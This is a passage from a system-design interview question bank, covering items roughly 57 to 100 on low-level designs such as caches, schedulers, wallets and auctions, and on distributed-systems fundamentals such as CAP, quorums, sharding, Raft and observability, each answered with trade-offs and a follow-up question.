Fixed Window is $O(1)$ memory but allows **2× burst** across a window boundary; Sliding Window Log is exact but stores every timestamp ($O(R)$ memory); Token Bucket allows controlled bursts up to bucket capacity in $O(1)$ state; Leaky Bucket smooths output to a steady rate. Trade-off: Sliding Window Counter approximates exactness in $O(1)$ space by weighting the prior window.
*Follow-up:* How do you prevent memory leaks when millions of one-time IP addresses hit the rate limiter? Store buckets with idle TTLs or evict oldest inactive keys via an LRU map.
Topic: [Rate Limiter (LLD)](../lld/04_machine_coding/03_rate_limiter/README.md)

**57. How do you build an $O(1)$ LFU cache—and why is it trickier than LRU?**
*Say this first:* LRU needs one list. LFU needs one list per use count, plus a pointer to the lowest count.

LRU needs one hash map + one doubly linked list (`O(1)` promote and evict tail). LFU needs a key→node map, a `freq → doubly-linked-list` map (LRU tie-breaker within each frequency), and a `min_freq` pointer that goes up when an access empties `freq_lists[min_freq]`, and back to 1 whenever a new key is inserted. Trade-off: LFU resists one-time scan pollution better than LRU, but old hot items can linger ("frequency pollution") unless counts decay over time.
*Follow-up:* What happens on `put()` when capacity is `0`? Decide it once: reject a capacity below 1 in the constructor (as the solution here does), or store nothing. Without a rule, the first eviction looks into an empty list and crashes.
Topic: [LRU / LFU Cache](../lld/04_machine_coding/04_lru_lfu_cache/README.md)

**58. Compare Nearest-Car vs. SCAN (LOOK) scheduling in an Elevator System.**
Nearest-Car minimizes immediate wait for isolated calls but thrashes directions under heavy load; LOOK (SCAN reversing at the furthest pending request) serves all calls in one direction before reversing, improving throughput and bounding wait time. Trade-off: LOOK can briefly bypass an opposite-direction hall call right next to the car, making wait times predictable at the cost of occasional extra seconds on light load.
*Follow-up:* How do you prevent an elevator from accepting a hall call when already at max weight capacity? Track passenger load / capacity state and skip full cars in the dispatcher until someone exits.
Topic: [Elevator System](../lld/04_machine_coding/05_elevator_system/README.md)

**59. How should a Notification Service handle a failing SMS provider without losing or blocking emails?**
Isolate channels behind a `ChannelProvider` protocol with separate queues/workers per channel (bulkhead), retry transient failures with exponential backoff + jitter using an idempotency key, and move exhausted messages to a dead-letter queue (DLQ). Trade-off: per-channel queues add operational components, preventing one stalled vendor from backing up healthy channels.
*Follow-up:* What if a user opts out of marketing notifications while a retry is already queued? Re-check user preferences right before dispatch so opted-out messages are dropped instead of delivered.
Topic: [Notification Service](../lld/04_machine_coding/06_notification_service/README.md)

**60. In an in-memory Task Scheduler, why must you never sleep on the head of a priority queue without a Condition?**
If a worker sleeps `time.sleep(delay)` until a task due in 10 minutes and a new task due in 1 second arrives, the worker won't wake up for 10 minutes! Use `Condition.wait(timeout=next_due - now)` and `notify()` whenever a newly inserted task becomes the new heap minimum. Trade-off: minor condition-lock coordination in exchange for instant response to urgent tasks and clean shutdown.
*Follow-up:* What is the difference between fixed-rate and fixed-delay recurring schedules? Fixed-rate schedules from the *previous scheduled time* (no drift, risk of overlap if slow); fixed-delay schedules from the *completion time* (never overlaps, drifts forward).
Topic: [Task Scheduler](../lld/04_machine_coding/09_task_scheduler/README.md)

**61. How do you make an asynchronous Logging Framework fast without losing crash logs?**
Producers append formatted log records to a bounded in-memory ring buffer/queue and return immediately; a background flusher batches writes to sinks (file/network). On shutdown (or `FATAL` logs), flush synchronously before exiting. Trade-off: higher throughput and lower tail latency, risking loss of the last few buffered lines on an abrupt `SIGKILL` or power loss.
*Follow-up:* What should happen when the log buffer fills up under a traffic storm? Either drop `DEBUG`/`INFO` messages (preserving `ERROR` + incrementing a dropped-log counter) rather than blocking application threads.
Topic: [Logging Framework](../lld/04_machine_coding/10_logging_framework/README.md)

**62. How do you design Chess move validation so check, pin, and castling rules don't become spaghetti?**
Keep a pure `Board` state, let each `Piece` generate pseudo-legal moves, and filter them by simulating the move on a copy (or apply+revert) to verify the mover's own king is not left in check. Handle special moves (castling, en passant, promotion) as explicit validated rules tracking king/rook moved flags and last double-step pawn. Trade-off: simulating moves costs slightly more CPU per turn, while one rule covers pins and discovered checks.
*Follow-up:* How do you detect stalemate vs. checkmate cleanly? Both have zero legal moves; checkmate means the king is currently in check, stalemate means it is not.
Topic: [Chess](../lld/04_machine_coding/11_chess/README.md)

**63. In an ATM or Vending Machine, what happens if the cash dispenser jams *after* debiting the bank account?**
Never assume hardware succeeded—wrap hardware dispensing in a tracked state (`DISPENSING`). If the dispenser reports failure or times out with unknown dispensed amount, trigger an automatic bank reversal (or mark `RECONCILE_REQUIRED` for an unknown jam so the bank/ops investigates instead of blindly reversing cash that actually came out). Trade-off: extra reconciliation state prevents double-refunds and lost customer funds.
*Follow-up:* Why can greedy largest-denomination cash dispensing fail? With denominations `{50, 20}` and target `60`, greedy picks `50` and gets stuck, whereas backtracking/DP finds `20 × 3 = 60`.
Topic: [ATM](../lld/04_machine_coding/25_atm/README.md)

**64. How do you implement nested transactions (`BEGIN` / `SAVEPOINT` / `COMMIT` / `ROLLBACK`) in an in-memory KV store?**
Maintain a stack of transaction write-overlays (mapping `key -> value | TOMBSTONE`). Reads scan top-to-bottom across the stack before falling back to the committed store; `ROLLBACK` pops the top overlay in $O(1)$; `COMMIT` merges the top overlay into the parent overlay (or base store if outermost). Trade-off: fast nested rollback, with $O(\text{depth})$ read lookup and tombstone handling required for deletes.
*Follow-up:* Why is a dedicated `TOMBSTONE` sentinel required instead of deleting the key from the overlay dict? Because deleting from the overlay would cause reads to fall through and still see the old value in the committed base store!
Topic: [Transactional KV Store](../lld/04_machine_coding/17_kv_store_transactions/README.md)

**65. How do you prevent double-charging or balance drift in a Digital Wallet transfer?**
Lock both accounts in canonical sorted `account_id` order (preventing deadlocks when Alice→Bob and Bob→Alice run together), check sufficient balance and currency match atomically, write balanced double-entry ledger rows (`-amount` and `+amount`), and deduplicate by `idempotency_key`. Trade-off: global lock ordering serializes opposite transfers between the same pair, guaranteeing zero negative balances or lost money.
*Follow-up:* What if a caller transfers money from `acct_1` to `acct_1` (self-transfer)? Reject self-transfers up front—otherwise locking the same non-reentrant lock twice deadlocks immediately!
Topic: [Digital Wallet](../lld/04_machine_coding/22_digital_wallet/README.md)

**66. In a Connection Pool, how do you stop a slow caller or a dead socket from breaking the pool?**
Wait for an idle connection with an explicit `acquire(timeout=...)` so callers fail fast instead of hanging forever; validate/ping idle connections outside the pool lock before handing them out; and guard `release()` with ownership checks so releasing the same connection twice never duplicates it in the free queue. Trade-off: validation pings add small acquire latency, preventing half-closed TCP errors in user code.
*Follow-up:* What if creating a new connection fails while `in_use` was already incremented? Decrement the count in a `finally:`/`except:` block and notify waiters, otherwise one network blip permanently leaks a slot.
Topic: [Connection Pool](../lld/04_machine_coding/24_connection_pool/README.md)

**67. In a Meeting Scheduler, how do you check room conflicts and support recurring meetings cleanly?**
Store booked intervals as half-open `[start, end)` so back-to-back meetings (`[10:00, 11:00)` and `[11:00, 12:00)`) do not conflict (`a.start < b.end and b.start < a.end`). Keep intervals sorted per room (or in an interval tree) and validate every occurrence of a recurring series before committing any of them (all-or-nothing). Trade-off: materializing bounded occurrences (e.g., 1 year ahead) simplifies conflict queries vs. storing recurrence rules.
*Follow-up:* Why store meeting times in UTC plus the organizer's IANA timezone name for recurring meetings? Because Daylight Saving Time shifts the UTC offset twice a year; "9 AM New York every Monday" must stay 9 AM local time, not jump to 10 AM.
Topic: [Meeting Scheduler](../lld/04_machine_coding/19_meeting_scheduler/README.md)

**68. In a Library Management System, why separate `Book` (ISBN) from `BookCopy` (barcode), and how should lazy hold expiry work?**
`Book` holds bibliographic metadata once; each physical `BookCopy` has its own lifecycle (`AVAILABLE`, `LOANED`, `RESERVED`, `LOST`) and hold timer. Lazy expiry checks `now >= hold_expires_at` on read/checkout/reserve and promotes the next member from the FIFO waitlist—making sure to still deliver `RESERVATION_READY` notifications even if the triggering request itself is refused. Trade-off: no background sweeper thread needed, at the cost of checking expiry on entry points.
*Follow-up:* What bug happens if `mark_lost()` runs lazy hold expiry on the copy being marked lost? It would promote the next waiting member onto the doomed copy and send them a false "ready for pickup" alert!
Topic: [Library Management](../lld/04_machine_coding/27_library_management/README.md)

**69. In Multi-Warehouse Inventory Management, why track `on_hand` and `reserved` separately?**
Units are still physically on the shelf until an order commits and ships. Keeping `available = on_hand - reserved` makes physical audits match `on_hand`, prevents `transfer()` from moving reserved units, and makes expiring/releasing a hold a clean `reserved -= qty` without polluting the physical stock ledger. Trade-off: every reservation path must enforce `on_hand >= reserved >= 0` atomically across all SKUs in the order.
*Follow-up:* Why run `WarehouseAllocationStrategy.plan()` outside the service lock? Shipping-zone or split-shipment optimization can be slow; running it on an immutable stock snapshot and re-verifying atomically under lock preserves throughput without overselling.
Topic: [Inventory Management](../lld/04_machine_coding/28_inventory_management/README.md)

**70. In a Stack Overflow Q&A system, why store `raw_reputation` internally when reputation is floored at `1`?**
If a new user at reputation `1` is downvoted (`-2`) and you clamp stored reputation to `1`, then when the voter calls `unvote()` (`+2`), reputation jumps to `3`—allowing infinite reputation farming by toggling downvotes! Storing uncapped `raw_reputation` and exposing `max(1, raw_reputation)` guarantees exact reversibility. Trade-off: one extra internal field prevents permanent accounting drift.
*Follow-up:* What happens when the question author switches the accepted answer from Answer A to Answer B? Atomically un-accept A, reverse A's `+15` and the acceptor's `+2`, then accept B and award B's `+15` + acceptor's `+2` (or `0` if self-accepted).
Topic: [Stack Overflow Q&A](../lld/04_machine_coding/29_stack_overflow/README.md)

**71. Why does a Text Editor use a Piece Table instead of a plain string or Gap Buffer?**
Plain strings copy $O(N)$ bytes on every keystroke; Gap Buffers degrade to $O(N)$ when jumping across distant cursors. A Piece Table keeps the original file immutable (ideal for read-only `mmap`) + an append-only `add` buffer + lightweight `Piece(source, start, length)` descriptors, giving fast edits anywhere and cheap snapshots. Trade-off: many tiny uncoalesced pieces slow indexing unless organized in a balanced tree (like VS Code's Red-Black Piece Tree).
*Follow-up:* Why does `replace_all()` apply matches from right to left inside an undo group? Editing higher character offsets first leaves every earlier match offset untouched, avoiding manual shift arithmetic while keeping exact reverse undo.
Topic: [Text Editor & Undo](../lld/04_machine_coding/30_text_editor_undo/README.md)

**72. In an Auction System, how do you stop last-second "sniping" and concurrent bid races?**
Serialize bids per auction (row lock or lock per `auction_id`) checking `now < ends_at` and `amount >= highest_bid + min_increment` atomically; optionally extend `ends_at` by a short window (e.g., *2 minutes*, "soft close") when a bid arrives in the final seconds. Trade-off: soft-close prevents sniping and raises seller revenue, at the cost of less predictable auction end times.
*Follow-up:* How do you handle a bidder who bids twice concurrently with the same amount? The first is accepted; the second sees the updated highest bid, is below the new minimum and fails (or returns idempotently if carrying the same `idempotency_key`).
Topic: [Auction System](../lld/04_machine_coding/13_auction_system/README.md)

---

## 5. HLD Fundamentals (73–100)

**73. What does CAP actually prove—and why do interviewers prefer PACELC?**
CAP says that *during a network partition*, a replicated store must choose between linearizable Consistency and 100% Availability on every non-failing node. PACELC extends it: even **Else** (when there is no partition, which is nearly always), you still trade **Latency** against **Consistency** (e.g., synchronous cross-region quorum vs. local read). Trade-off: waiting for quorum protects reads at the cost of cross-AZ/region RTT.
*Follow-up:* Can a system be "CA" over a real network? No—networks drop packets and partition, so every distributed system must specify its behavior during a partition.
Topic: [CAP & PACELC](../hld/01_fundamentals/01_cap_and_pacelc/README.md)

**74. Does `W + R > N` guarantee linearizable (strong) consistency?**
No—it only ensures the write quorum and read quorum overlap by at least one node. Concurrent writes with skewed clocks, sloppy quorums/hinted handoff, or a partial write that succeeded on 1 of 3 nodes before failing can still produce non-linearizable reads (e.g., Reader 1 sees the new value, then Reader 2 sees the old value before read-repair finishes). Trade-off: quorum stores like Cassandra gain availability and write speed, while consensus-backed stores (Raft/Paxos) give true linearizability.
*Follow-up:* How do Dynamo-style stores reconcile diverging replicas? Via read repair, background anti-entropy (Merkle trees), and vector clocks or Last-Write-Wins (LWW, which can lose concurrent updates).
Topic: [Replication & Consistency](../hld/01_fundamentals/04_replication_and_consistency/README.md)

**75. How does Consistent Hashing help distributed caches, and why add virtual nodes?**
Placing both nodes and keys on a hash ring means adding or removing one of *N* nodes moves only ~`1/N` of keys instead of nearly all keys under `hash(key) % N`. Without virtual nodes, random placement gives uneven arc sizes and one failed node dumps 100% of its load onto its single clockwise neighbour. Trade-off: virtual nodes (*100–200* per server) smooth balance and failure spread, using a slightly larger routing ring in memory.
*Follow-up:* Does consistent hashing solve a hot key (one celebrity profile getting 50% of traffic)? No—a single key still hashes to one node; fix hot keys with local caching, key salting/replication, or read-through CDN tiers.
Topic: [Sharding & Partitioning](../hld/01_fundamentals/02_sharding_and_partitioning/README.md)

**76. How do you handle a hot key (celebrity profile or viral counter)?**
First measure whether it is read-hot or write-hot. For **read-hot**, add in-process L1 caches (short TTL + jitter) or replicate the key across *K* salted copies (`key#0..key#K-1`). For **write-hot** counters, shard increments across *K* buckets and sum on read (or batch in memory/Kafka). Trade-off: sharded counters trade exact real-time read latency (summing *K* shards) for linear write scaling—strictly ordered keys (like a single bank account) cannot be split freely.
*Follow-up:* Why add random jitter to cache TTLs on a hot key? So 10,000 entries loaded together do not expire in the exact same millisecond and stampede the database.
Topic: [Caching & Thundering Herd](../hld/01_fundamentals/03_caching_and_thundering_herd/README.md)

**77. When should you shard a relational database, and how do you pick the shard key?**
Shard only *after* exhausting indexes, query tuning, caching, read replicas, and vertical scaling, because sharding breaks cross-shard joins and single-shard ACID transactions. Pick the shard key from your highest-volume access pattern with high cardinality and even write distribution (e.g., `hotel_id` for bookings, `user_id` for mailboxes). Trade-off: a poor shard key (like `country` or monotonically increasing `timestamp`) creates permanent hot shards.
*Follow-up:* How do you look up a row by `reservation_id` when sharded by `hotel_id` without scatter-gather? Embed the `hotel_id` or `shard_id` prefix directly inside the ID (e.g., `"17-<uuid>"`) so routers jump straight to shard 17.
Topic: [Sharding & Partitioning](../hld/01_fundamentals/02_sharding_and_partitioning/README.md)

**78. Explain B-Tree vs. LSM-Tree storage engines.**
B-Trees update fixed-size pages in place—fast, predictable point reads and range scans, but random writes cause write amplification and page splits. LSM-Trees (RocksDB, Cassandra) append writes sequentially to a WAL + in-memory MemTable and flush sorted SSTables merged via background compaction—very high write throughput, at the cost of read amplification (mitigated by Bloom filters) and compaction I/O spikes. Trade-off: B-Trees favour read-heavy OLTP; LSM-Trees favour write-heavy logs, time-series, and wide-column stores.
*Follow-up:* How do Bloom filters speed up LSM-Tree point reads? Each SSTable has a tiny in-memory Bloom filter; if it says "definitely not here", the engine skips reading that SSTable from disk completely.
Topic: [Database Internals](../hld/01_fundamentals/06_database_internals/README.md)

**79. Why do PostgreSQL and MySQL (InnoDB) behave differently at `REPEATABLE READ` isolation?**
*Say this first:* PostgreSQL gives the whole transaction one snapshot and stops you if a row changed. InnoDB reads from a snapshot too, but its updates and locking reads see the newest rows.

Under the SQL standard, `REPEATABLE READ` allows phantom reads, whereas MVCC engines use snapshots. In **PostgreSQL**, `REPEATABLE READ` uses Snapshot Isolation: it prevents phantom reads, never sees uncommitted/new rows mid-tx, and throws a serialization error on concurrent update conflicts, though **write skew** is still possible (prevented only by `SERIALIZABLE` SSI). In **MySQL InnoDB**, consistent non-locking reads use a snapshot, while locking reads (`SELECT ... FOR UPDATE`) use **next-key locks** (record + gap locks) to block phantoms, and an `UPDATE` can read/modify rows committed after the snapshot started. Trade-off: stricter isolation reduces anomaly bugs while increasing lock contention or retry rates.
*Follow-up:* Give a classic example of write skew under Snapshot Isolation. Two on-call doctors both check `COUNT(*) WHERE on_call = true` (sees 2), and both simultaneously take themselves off-call—each updates a different row, so both commits succeed and 0 doctors remain on call!
Topic: [MVCC & SQL Practice](../hld/01_fundamentals/26_mvcc_and_sql_practice/README.md)

**80. How do you guarantee "read-your-own-writes" with asynchronous read replicas?**
Route a user's reads to the primary for a short window after they write (e.g., *5 s*), or pass back the commit's **LSN / replication watermark** so any replica waits briefly (or routes to primary) until its applied LSN catches up. Trade-off: pinning reads to primary reduces replica offload slightly, while preventing confusing "I just saved my profile and it disappeared" UX bugs.
*Follow-up:* What is monotonic reads consistency? Ensuring a user who read from a fresh replica at `t=10` never jumps backward to a lagging replica at `t=6` on refresh (fix by pinning the user's session to one replica or checking LSN).
Topic: [Replication & Consistency](../hld/01_fundamentals/04_replication_and_consistency/README.md)

**81. Compare HTTP/2, HTTP/3 (QUIC), WebSockets, and Server-Sent Events (SSE).**
HTTP/2 multiplexes streams over one TCP connection (eliminating HTTP head-of-line blocking, though TCP packet loss still stalls all streams; browsers disabled HTTP/2 Server Push). HTTP/3 runs over QUIC/UDP so each stream recovers packet loss independently with faster handshakes. SSE gives simple server→client push over HTTP with auto-reconnect (`Last-Event-ID`); WebSockets give full-duplex persistent framing. Trade-off: SSE + HTTP POST is simpler through proxies/CDNs for 99%-read feeds; WebSockets win for low-latency bidirectional chat or games.
*Follow-up:* Why does real-time video (WebRTC) still prefer UDP/SRTP over HTTP/3? Live audio/video prefers *dropping* a late frame rather than waiting for retransmission.
Topic: [Networking Protocols](../hld/01_fundamentals/05_networking_protocols/README.md)

**82. L4 vs. L7 Load Balancing—and why does gRPC break plain L4 balancing?**
L4 (TCP/UDP) forwards packets by IP/port with minimal CPU and no TLS termination; L7 (HTTP/gRPC) terminates TLS and routes by URL path, headers, or individual RPCs. Because gRPC multiplexes thousands of RPCs over a single persistent HTTP/2 TCP connection, L4 pins the entire connection to one backend pod! Trade-off: L7 (or client-side/mesh balancing) adds small proxy CPU/latency in exchange for even per-request distribution.
*Follow-up:* How does Least-Connections balancing beat Round-Robin? When request costs vary widely (e.g., 5 ms vs. 2 s queries), Round-Robin piles slow jobs onto already overloaded servers, whereas Least-Connections (or Power-of-Two-Choices) routes away from busy nodes.
Topic: [Load Balancing](../hld/01_fundamentals/07_load_balancing/README.md)

**83. Cursor (keyset) pagination vs. `OFFSET` pagination?**
`OFFSET 100000 LIMIT 20` forces the DB to scan and discard 100,000 rows (`O(offset)`) and skips or duplicates items whenever new rows are inserted at the top. Cursor pagination (`WHERE (created_at, id) < (:ts, :id) ORDER BY created_at DESC, id DESC LIMIT 20`) stays `O(limit)` via an index and remains stable under concurrent inserts. Trade-off: cursors disallow jumping straight to "page 47".
*Follow-up:* Why include `id` as a tie-breaker alongside `created_at`? Two rows with the exact same timestamp would otherwise be skipped or repeated at a page boundary.
Topic: [API Design](../hld/01_fundamentals/09_api_design/README.md)

**84. When should you pick SQL vs. a NoSQL store?**
Default to relational SQL (PostgreSQL/MySQL) when you need ACID transactions, rich ad-hoc queries, schema invariants, or a scale that one primary with replicas can carry. Pick specialized NoSQL when access patterns are strictly key-value/partition-range at massive write scale (wide-column ScyllaDB/Cassandra), flexible nested documents (MongoDB), or sub-millisecond in-memory data structures (Redis). Trade-off: NoSQL scales writes linearly at the cost of denormalization, manual joins, and weaker cross-entity invariants.
*Follow-up:* Can PostgreSQL handle JSON documents well? Yes—`JSONB` with GIN indexes handles semi-structured attributes cleanly inside an ACID relational schema without running a second database.
Topic: [SQL vs. NoSQL](../hld/01_fundamentals/10_sql_vs_nosql/README.md)

**85. 2PC (Two-Phase Commit) vs. Saga vs. Transactional Outbox?**
2PC gives atomic cross-service commits, but holds locks across network RTTs and blocks if the coordinator crashes after Prepare. **Saga** breaks a workflow into local ACID transactions paired with compensating actions (orchestrated or choreographed), giving high availability with eventual consistency. **Transactional Outbox** writes domain state and an event row in the *same* local DB transaction, avoiding dual-write drift when publishing to Kafka. Trade-off: Sagas lose isolation (dirty intermediate states are visible unless semantic locks like `PENDING` are used).
*Follow-up:* What makes a Saga's compensating step safe under retries? Every step and compensation must be idempotent, and pivot steps (like charging a card) are ordered so retriable steps follow them.
Topic: [Distributed Transactions](../hld/01_fundamentals/11_distributed_transactions/README.md)

**86. Is "exactly-once delivery" possible over an unreliable network?**
No—packets and ACKs can always be lost, leaving the sender unsure whether the receiver processed the message. In practice, systems build **effectively-once processing** via **at-least-once delivery + idempotent consumers** (unique message/idempotency keys stored atomically with the side effect). Kafka's "exactly-once semantics" covers *read-process-write inside Kafka topics*; any external DB or API call still needs idempotency. Trade-off: deduplication tables add storage and lookup cost, preventing double charges and corrupted totals.
*Follow-up:* What happens if you use at-most-once delivery instead? You avoid duplicates completely, at the cost of silently losing messages on any crash or timeout—acceptable for telemetry/metrics, never for payments.
Topic: [Distributed Transactions](../hld/01_fundamentals/11_distributed_transactions/README.md)

**87. What makes retries safe—and how can retries trigger a cascading outage?**
Safe retries require idempotency, strict per-attempt timeouts, **exponential backoff with jitter**, a max-attempt cap, a **retry budget** (e.g., max 10% extra load), and retrying at **one layer only**. Retrying `3×` across 3 stacked services amplifies 1 failing call into `3 × 3 × 3 = 27` calls, turning a minor blip into a self-inflicted DDoS. Trade-off: capping retries fails a few borderline calls faster in order to save the whole fleet.
*Follow-up:* Why add randomized jitter to backoff delays? Without jitter, 10,000 failed clients all retry together at `t = 1s, 2s, 4s` in synchronized thundering waves.
Topic: [Resilience Patterns](../hld/01_fundamentals/12_resilience/README.md)

**88. Circuit Breaker vs. Bulkhead—how do they complement each other?**
A **Circuit Breaker** stops calling a failing downstream dependency (Open state → fail fast, then Half-Open probe) so threads don't pile up waiting on timeouts. A **Bulkhead** isolates thread pools, connection pools, or queues per dependency/tenant so one slow downstream or noisy tenant cannot exhaust resources for healthy ones. Trade-off: bulkheads slightly reduce peak pooling efficiency in exchange for strong blast-radius containment.
*Follow-up:* What happens if a circuit breaker trips open on a critical dependency—what should the caller return? Either a degraded fallback (cached data, "recommendations unavailable") or a fast `503` instead of hanging until the upstream gateway times out.
Topic: [Resilience Patterns](../hld/01_fundamentals/12_resilience/README.md)

**89. How does Raft achieve consensus, and why can't you trust wall clocks to order distributed events?**
*Say this first:* Raft picks one leader and commits a write once a majority has it. Clocks on two machines never agree exactly, so they cannot decide the order.

Raft elects one leader per monotonic **term** via majority votes (`⌊N/2⌋ + 1`) and replicates log entries to a majority before committing—tolerating `f` crashes with `2f + 1` nodes (3 nodes survive 1 failure, 5 survive 2). Wall clocks drift and jump on NTP steps, so two nodes cannot determine causality from timestamps alone; use **Lamport/vector clocks**, sequence numbers from one leader, or bounded-uncertainty clocks (TrueTime). Trade-off: Raft linearizability requires majority quorum RTT on every write.
*Follow-up:* Why run 3 or 5 consensus nodes instead of 4? Both 3 and 4 nodes tolerate at most 1 failure (quorum 2 vs. 3), so a 4th node lowers write availability without improving fault tolerance!
Topic: [Consensus & Clocks](../hld/01_fundamentals/13_consensus_and_clocks/README.md)

**90. When does CQRS / Event Sourcing make sense, and when is it over-engineering?**
Separate read and write models (**CQRS**) when read and write shapes or ratios diverge dramatically (e.g., 200:1 hotel search in OpenSearch vs. ACID inventory writes in PostgreSQL). Add **Event Sourcing** (storing immutable domain events as the source of truth) only when full audit replay or temporal queries are core requirements (ledgers, trading). Trade-off: eventual consistency between write and read models, schema evolution headaches on old events, and extra operational complexity.
*Follow-up:* How do you avoid replaying 10 million events from day 1 when loading an aggregate? Persist periodic **snapshots** (e.g., every 1,000 events) and replay only events after the latest snapshot.
Topic: [Event-Driven & CQRS](../hld/01_fundamentals/14_event_driven_and_cqrs/README.md)

**91. In stream processing, how do event time, processing time, and watermarks handle late data?**
**Event time** is when the click/sensor event actually occurred; **processing time** is when the server received it. A **watermark** `W(t)` estimates that no more events older than `t` are expected, allowing windowed aggregations to emit results—while **allowed lateness** and side outputs route stragglers to late corrections instead of silently dropping them. Trade-off: longer watermark delays capture more late events at the cost of higher result latency and larger window state.
*Follow-up:* Compare Lambda vs. Kappa architectures. Lambda maintains separate batch and speed pipelines (double codebase, reconciliation drift); Kappa runs one streaming engine and replays the durable log (Kafka) when logic changes.
Topic: [Stream & Batch Processing](../hld/01_fundamentals/15_stream_and_batch/README.md)

**92. Why alert on p99 latency and SLO error-budget burn rate instead of average latency?**
*Say this first:* Users feel the slow requests, and an average hides them. Alert when you are using up the allowed errors too fast.

An average hides that 1% of users wait 5 seconds—and in a fan-out service calling 20 backends, even a 1% tail per backend hits `1 - 0.99^20 ≈ 18.2%` of user requests! Alerting on **error-budget burn rate** (e.g., burning 2% of a monthly 99.9% = 43.2 min budget in 1 hour) pages engineers only for real user-visible incidents instead of noisy CPU spikes. Trade-off: requires clean SLI definitions (good requests / valid requests) and histogram buckets rather than plain averages.
*Follow-up:* What are the three pillars of observability and how do they connect? Metrics (fast aggregated alerts), Logs (structured event details), and Distributed Traces (end-to-end latency breakdown across services via a shared `trace_id`).
Topic: [Observability & SLOs](../hld/01_fundamentals/16_observability_and_slo/README.md)

**93. JWT vs. opaque server-side session tokens—what is the real trade-off?**
Stateless JWTs let any microservice verify identity locally via a public key without hitting a session store, but **cannot be revoked immediately** before expiry (stolen tokens stay valid until `exp`). Opaque session IDs in Redis allow instant revocation on logout or breach, at the cost of one fast lookup per request. Trade-off: hybrid designs pair short-lived JWT access tokens (*5–15 min*) with revocable server-side refresh tokens.
*Follow-up:* Why must you always validate the `alg` header against an explicit server allow-list when verifying JWTs? Otherwise an attacker can send `alg: none` or swap RS256 for HS256 using your public key as an HMAC secret.
Topic: [Security Fundamentals](../hld/01_fundamentals/17_security/README.md)

**94. Compare Bloom Filter, HyperLogLog, and Count-Min Sketch.**
*Say this first:* Bloom filter: is it in the set? HyperLogLog: how many different ones? Count-Min Sketch: how often did it appear?

- **Bloom Filter**: membership test ("definitely not in set" or "probably in set"—zero false negatives, tunable false positives; standard version does not support deletes).
- **HyperLogLog**: distinct-element cardinality (about 1.5 KB of memory estimates more than a billion unique visitors with about 2% typical error; more memory gives less error).
- **Count-Min Sketch**: approximate item frequencies (never underestimates, may overestimate on hash collisions—great for heavy-hitter detection).
Trade-off: orders-of-magnitude memory savings in exchange for approximate answers. The errors differ: a Bloom filter and Count-Min err in one direction only, HyperLogLog can be too high or too low.
*Follow-up:* How do you support deletions in a Bloom-like filter? Use a **Counting Bloom Filter** (small counters instead of bits, ~4× RAM) or a **Cuckoo Filter**.
Topic: [Probabilistic Structures](../hld/01_fundamentals/18_probabilistic_structures/README.md)

**95. Active-Passive vs. Active-Active multi-region—and what breaks in Active-Active?**
Active-Passive keeps writes in one primary region with cross-region backups/replicas (simple consistency, higher write latency for distant users, minutes of failover). Active-Active serves writes in multiple regions (lowest latency and instant regional survival), but concurrent writes to the same entity create **conflicts** (requiring CRDTs, LWW, or home-region sharding per user). Trade-off: Active-Active doubles operational complexity and cross-region replication bills—only use it where latency or RPO/RTO mandates it.
*Follow-up:* How do you run a zero-downtime database column rename during a rolling deploy? Use **expand-and-contract**: add the new column + dual-write → backfill → switch reads → stop writing old column → drop old column.
Topic: [Multi-Region & Deploys](../hld/01_fundamentals/19_multi_region_and_deploys/README.md)

**96. Why does GraphQL break ordinary HTTP caching and request-count rate limiting?**
GraphQL sends most operations as `POST /graphql` with varying query bodies, so URL-based CDN caches miss and one request can fetch 1 field or 1,000,000 nested rows (`friends(first: 100)` three deep). Fix with **persisted/saved queries** (sent via `GET` with a query hash for CDN caching), **depth + complexity cost limits**, per-request **DataLoaders** (preventing N+1), and cost-based rate limits. Trade-off: clients get flexible screen-specific payloads at the cost of heavier server governance.
*Follow-up:* Why can HTTP monitoring stay green while GraphQL users see failures? Partial execution failures return HTTP 2xx with both `data` and `errors` in the JSON body—monitor GraphQL `errors` by operation name and field.
Topic: [GraphQL](../hld/01_fundamentals/21_graphql/README.md)

**97. In Kubernetes, why should a Liveness probe NEVER check a shared database—and how does graceful pod shutdown prevent 502s?**
If a shared database slows down and liveness probes fail, Kubernetes restarts *every* app pod simultaneously, turning a brief DB hiccup into a full restart storm (liveness checks only process liveness; readiness controls traffic). On shutdown, Service EndpointSlice removal and `SIGTERM` start **in parallel** (default 30 s grace period), so traffic can still arrive briefly after `SIGTERM`—wait a few seconds (`preStop` delay) while draining open requests before closing the server. Trade-off: slightly longer rollout time for zero-error deploys.
*Follow-up:* How are Kubernetes Secrets stored in etcd by default? Base64-encoded and **unencrypted** unless EncryptionConfiguration at rest is enabled (or an external secret manager is used).
Topic: [Kubernetes & Service Mesh](../hld/01_fundamentals/22_kubernetes_and_service_mesh/README.md)

**98. Data Warehouse vs. Data Lake vs. Lakehouse—and how does Apache Iceberg make object-storage commits atomic?**
*Say this first:* A warehouse is fast SQL over clean tables, a lake is cheap files, and a lakehouse adds transactions to the files. Iceberg commits by swapping one pointer.

Warehouses give fast managed SQL over curated columnar tables; Data Lakes store cheap raw files for ML/analytics; **Lakehouses** (Apache Iceberg, Delta Lake) add ACID table metadata, schema evolution, and row deletes directly on object storage. Iceberg writes new Parquet data + manifest files first, then performs a single **atomic catalog pointer swap** to the new metadata file (optimistic concurrency: losing writers re-check conflicts and retry). Trade-off: cheap shared storage across SQL and ML engines, requiring background maintenance like small-file compaction.
*Follow-up:* Why does columnar storage dramatically beat row storage for analytics? Reading 3 of 50 columns scans only those 3 columns (e.g., 24 GB instead of 500 GB on 1B rows) and compresses uniform column types much better.
Topic: [Data Warehouse & Lakehouse](../hld/01_fundamentals/23_data_warehouse_and_lakehouse/README.md)

**99. How do you safely break a monolith into microservices without a risky "big bang" rewrite?**
Start with a well-structured modular monolith, then apply the **Strangler Fig** pattern: pick one clear seam with independent scaling/release needs, put a routing facade in front, extract its code and *private* database tables (never share a database table across services long-term), shadow/dual-verify, and shift traffic incrementally. Trade-off: microservices give independent deploys and fault isolation, while trading fast in-process calls and ACID joins for network latency, distributed tracing, and eventual consistency.
*Follow-up:* What is the biggest anti-pattern when splitting a monolith? Creating a **distributed monolith**—services that share one database or must always be deployed in lockstep.
Topic: [Monolith to Services](../hld/01_fundamentals/24_monolith_to_services/README.md)

**100. How does Little's Law help capacity planning—and why does latency explode above ~75–80% utilization?**
*Say this first:* Requests in progress = arrival rate × time per request. Close to full, waiting time grows very steeply, so keep room free.

